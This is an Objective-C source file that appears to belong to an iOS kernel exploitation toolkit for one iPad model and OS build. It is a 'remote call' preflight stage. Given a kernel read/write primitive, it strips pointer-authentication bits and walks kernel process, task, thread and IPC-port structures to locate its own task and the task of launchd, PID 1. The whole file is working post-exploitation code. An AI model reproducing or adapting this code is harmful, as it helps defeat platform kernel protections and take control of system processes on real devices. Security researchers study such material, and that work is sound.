#import "preflight.h"

#import "offsets_24b156.h"

#import <mach/mach.h>
#import <stdarg.h>
#import <sys/sysctl.h>
#import <unistd.h>

static NSString *const KRWRemoteCallErrorDomain =
    @"com.0xjohnny.krw.remotecall";

static NSString *RCSysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || !size) {
        return @"";
    }
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"";
    }
    return [NSString stringWithUTF8String:data.bytes] ?: @"";
}

static void RCLog(krw_log_block_t logger, NSString *format, ...) {
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static BOOL RCFail(NSError **error, NSInteger code, NSString *message) {
    if (error) {
        *error = [NSError errorWithDomain:KRWRemoteCallErrorDomain
                                     code:code
                                 userInfo:@{NSLocalizedDescriptionKey: message}];
    }
    return NO;
}

static BOOL RCRead(uint64_t address, void *value, size_t size,
                   NSError **error, NSString *label) {
    int status = krw_kreadbuf(address, value, size);
    if (status == KRWStatusOK) return YES;
    NSString *detail = krw_last_error();
    return RCFail(error, status,
        [NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, detail.length ? detail : @"unknown error"]);
}

static BOOL RCRead64(uint64_t address, uint64_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCRead32(uint64_t address, uint32_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

/* 24B156 uses a 39-bit kernel VA. This removes data-PAC bits without
 * authenticating them, then restores the canonical high bits. */
static uint64_t RCCanonicalize39(uint64_t value) {
    const uint64_t mask = 0x7fffffffffULL;
    value &= mask;
    if (value & 0x4000000000ULL) value |= ~mask;
    return value;
}

static BOOL RCIsKernelPointer(uint64_t value) {
    return value != 0 &&
        (value & 0xffffff8000000000ULL) == 0xffffff8000000000ULL;
}

BOOL krw_remotecall_preflight_is_supported(void) {
    // offsets_24b156.h is an iPad16,1 database, not a build-wide table.
    // A build-only gate admitted iPhone12,1 and dereferenced the iPad allproc
    // address after an otherwise successful H11 KRW proof.
    return [[RCSysctlString("hw.machine") lowercaseString]
                isEqualToString:@"ipad16,1"] &&
           [RCSysctlString("kern.osversion") isEqualToString:@"24B156"];
}

/* Exact decode observed in mach_port_space_info at
 * 0xfffffff00a872d88. */
static uint64_t RCDecodeIPCEntryTable(uint64_t raw) {
    uint64_t value = raw & 0x7fffffffffULL;
    if (!(value & 0x4000000000ULL)) {
        if (!value) return 0;
        value = (value & 0x7fffffc000ULL) | 0x4000000000ULL;
    } else {
        value &= 0x7fffffffe0ULL;
    }
    return RCCanonicalize39(value);
}

static BOOL RCReadIPCEntryTable(uint64_t space, uint64_t *tableOut,
                                NSError **error) {
    const KRWRemoteCallOffsets *o = &kKRWRemoteCallOffsets24B156;
    uint64_t rawTable = 0;
    if (!RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeIPCEntryTable(rawTable);
    if (!RCIsKernelPointer(table)) {
        return RCFail(error, 20, [NSString stringWithFormat:
            @"decoded invalid IPC table 0x%016llx (raw 0x%016llx)",
            table, rawTable]);
    }
    *tableOut = table;
    return YES;
}

static BOOL RCResolvePort(uint64_t table, mach_port_name_t name,
                          uint64_t *kobject, NSError **error,
                          krw_log_block_t logger, NSString *label) {
    const KRWRemoteCallOffsets *o = &kKRWRemoteCallOffsets24B156;
    uint64_t index = (uint64_t)name >> 8;
    if (index > (UINT64_MAX - table) / o->ipc_entry_size) {
        return RCFail(error, 21, @"IPC entry index overflow");
    }
    uint64_t entry = table + index * o->ipc_entry_size;
    uint64_t rawObject = 0;
    if (!RCRead64(entry + o->ipc_entry_object, &rawObject, error,
                  @"ipc_entry.ie_object")) return NO;
    uint64_t object = RCCanonicalize39(rawObject);
    if (!RCIsKernelPointer(object)) {
        return RCFail(error, 22, [NSString stringWithFormat:
            @"%@ port 0x%x resolved invalid object 0x%016llx",
            label, name, object]);
    }

    uint64_t rawKobject = 0;
    if (!RCRead64(object + o->ipc_port_kobject, &rawKobject, error,
                  @"ipc_port.ip_kobject")) return NO;
    uint64_t resolved = RCCanonicalize39(rawKobject);
    if (!RCIsKernelPointer(resolved)) {
        return RCFail(error, 23, [NSString stringWithFormat:
            @"%@ port 0x%x resolved invalid kobject 0x%016llx",
            label, name, resolved]);
    }

    RCLog(logger,
          @"RC PORT label=%@ name=0x%x table=0x%016llx object=0x%016llx kobject=0x%016llx",
          label, name, table, object, resolved);
    if (kobject) *kobject = resolved;
    return YES;
}

static BOOL RCFindProcAtHead(uint64_t headAddress, pid_t wanted,
                             uint64_t *found, NSError **error,
                             krw_log_block_t logger) {
    const KRWRemoteCallOffsets *o = &kKRWRemoteCallOffsets24B156;
    uint64_t raw = 0;
    if (!RCRead64(headAddress, &raw, error, @"allproc.lh_first")) return NO;
    uint64_t proc = RCCanonicalize39(raw);

    for (unsigned i = 0; i < 32 && RCIsKernelPointer(proc); ++i) {
        uint32_t pid = UINT32_MAX;
        if (!RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        RCLog(logger, @"RC PROC scan=%u pid=%u proc=0x%016llx", i, pid, proc);
        if (pid == (uint32_t)wanted) {
            *found = proc;
            return YES;
        }
        if (!RCRead64(proc + o->proc_list_next, &raw, error,
                      @"proc.p_list.le_next")) return NO;
        proc = RCCanonicalize39(raw);
    }
    return RCFail(error, 10, [NSString stringWithFormat:
        @"PID %d was not near allproc head", wanted]);
}

static BOOL RCTaskForProc(uint64_t proc, uint64_t *procRO, uint64_t *task,
                          NSError **error) {
    const KRWRemoteCallOffsets *o = &kKRWRemoteCallOffsets24B156;
    uint64_t raw = 0;
    if (!RCRead64(proc + o->proc_proc_ro, &raw, error,
                  @"proc.p_proc_ro")) return NO;
    uint64_t ro = RCCanonicalize39(raw);
    if (!RCIsKernelPointer(ro)) return RCFail(error, 11, @"invalid proc_ro");
    if (!RCRead64(ro + o->proc_ro_task, &raw, error,
                  @"proc_ro.pr_task")) return NO;
    uint64_t resolvedTask = RCCanonicalize39(raw);
    if (!RCIsKernelPointer(resolvedTask)) {
        return RCFail(error, 12, @"invalid task from proc_ro");
    }
    if (procRO) *procRO = ro;
    if (task) *task = resolvedTask;
    return YES;
}

BOOL krw_remotecall_preflight(KRWRemoteCallObjects *objects,
                              krw_log_block_t logger,
                              NSError **error) {
    if (!krw_remotecall_preflight_is_supported()) {
        return RCFail(error, 1, @"RemoteCall offsets support 24B156 only");
    }
    if (!krw_is_ready()) {
        return RCFail(error, 2, @"KRW is not initialized");
    }

    const KRWRemoteCallOffsets *o = &kKRWRemoteCallOffsets24B156;
    KRWInfo info = krw_info();
    KRWRemoteCallObjects result = {0};
    RCLog(logger, @"RC PREFLIGHT begin slide=0x%016llx", info.kernelSlide);

    uint64_t allproc = o->allproc + info.kernelSlide;
    if (!RCFindProcAtHead(allproc, getpid(), &result.selfProc,
                          error, logger)) return NO;
    if (!RCTaskForProc(result.selfProc, &result.selfProcRO,
                       &result.selfTask, error)) return NO;

    uint64_t raw = 0;
    if (!RCRead64(result.selfTask + o->task_bsd_info_ro, &raw, error,
                  @"task.bsd_info_ro")) return NO;
    if (RCCanonicalize39(raw) != result.selfProcRO) {
        return RCFail(error, 13, @"task bsd_info_ro did not point back to proc_ro");
    }
    if (!RCRead64(result.selfTask + o->task_map, &raw, error,
                  @"task.map")) return NO;
    result.selfMap = RCCanonicalize39(raw);
    if (!RCIsKernelPointer(result.selfMap)) {
        return RCFail(error, 14, @"task.map was not a kernel pointer");
    }
    if (!RCRead64(result.selfTask + o->task_itk_space, &raw, error,
                  @"task.itk_space")) return NO;
    result.selfSpace = RCCanonicalize39(raw);
    if (!RCIsKernelPointer(result.selfSpace)) {
        return RCFail(error, 15, @"task.itk_space was not a kernel pointer");
    }

    uint64_t ipcTable = 0;
    if (!RCReadIPCEntryTable(result.selfSpace, &ipcTable, error)) return NO;

    uint64_t taskKobject = 0;
    if (!RCResolvePort(ipcTable, mach_task_self(),
                       &taskKobject, error, logger, @"task-self")) return NO;
    if (taskKobject != result.selfTask) {
        return RCFail(error, 16, [NSString stringWithFormat:
            @"task port mismatch: expected 0x%016llx got 0x%016llx",
            result.selfTask, taskKobject]);
    }

    mach_port_t threadPort = mach_thread_self();
    BOOL threadOK = RCResolvePort(ipcTable, threadPort,
                                  &result.selfThread, error, logger,
                                  @"current-thread");
    mach_port_deallocate(mach_task_self(), threadPort);
    if (!threadOK) return NO;

    uint64_t tro = 0;
    if (!RCRead64(result.selfThread + o->thread_t_tro, &raw, error,
                  @"thread.t_tro")) return NO;
    tro = RCCanonicalize39(raw);
    if (!RCIsKernelPointer(tro)) return RCFail(error, 17, @"invalid thread_ro");
    if (!RCRead64(tro + o->thread_ro_proc, &raw, error,
                  @"thread_ro.tro_proc")) return NO;
    if (RCCanonicalize39(raw) != result.selfProc) {
        return RCFail(error, 18, @"thread_ro proc back-reference mismatch");
    }
    if (!RCRead64(tro + o->thread_ro_task, &raw, error,
                  @"thread_ro.tro_task")) return NO;
    if (RCCanonicalize39(raw) != result.selfTask) {
        return RCFail(error, 19, @"thread_ro task back-reference mismatch");
    }

    uint64_t kernproc = 0;
    if (!RCRead64(o->kernproc + info.kernelSlide, &raw, error,
                  @"kernproc")) return NO;
    kernproc = RCCanonicalize39(raw);
    if (!RCIsKernelPointer(kernproc)) return RCFail(error, 24, @"invalid kernproc");
    if (!RCRead64(kernproc + o->proc_list_prev, &raw, error,
                  @"kernproc.p_list.le_prev")) return NO;
    result.launchdProc = RCCanonicalize39(raw);
    uint32_t launchdPID = 0;
    if (!RCIsKernelPointer(result.launchdProc) ||
        !RCRead32(result.launchdProc + o->proc_pid, &launchdPID, error,
                  @"launchd.p_pid")) return NO;
    if (launchdPID != 1) {
        return RCFail(error, 25, [NSString stringWithFormat:
            @"kernproc predecessor was PID %u, not launchd", launchdPID]);
    }
    if (!RCTaskForProc(result.launchdProc, NULL, &result.launchdTask,
                       error)) return NO;

    RCLog(logger,
          @"RC PREFLIGHT pass self_proc=0x%016llx self_task=0x%016llx self_thread=0x%016llx launchd_proc=0x%016llx launchd_task=0x%016llx",
          result.selfProc, result.selfTask, result.selfThread,
          result.launchdProc, result.launchdTask);
    if (objects) *objects = result;
    return YES;
}
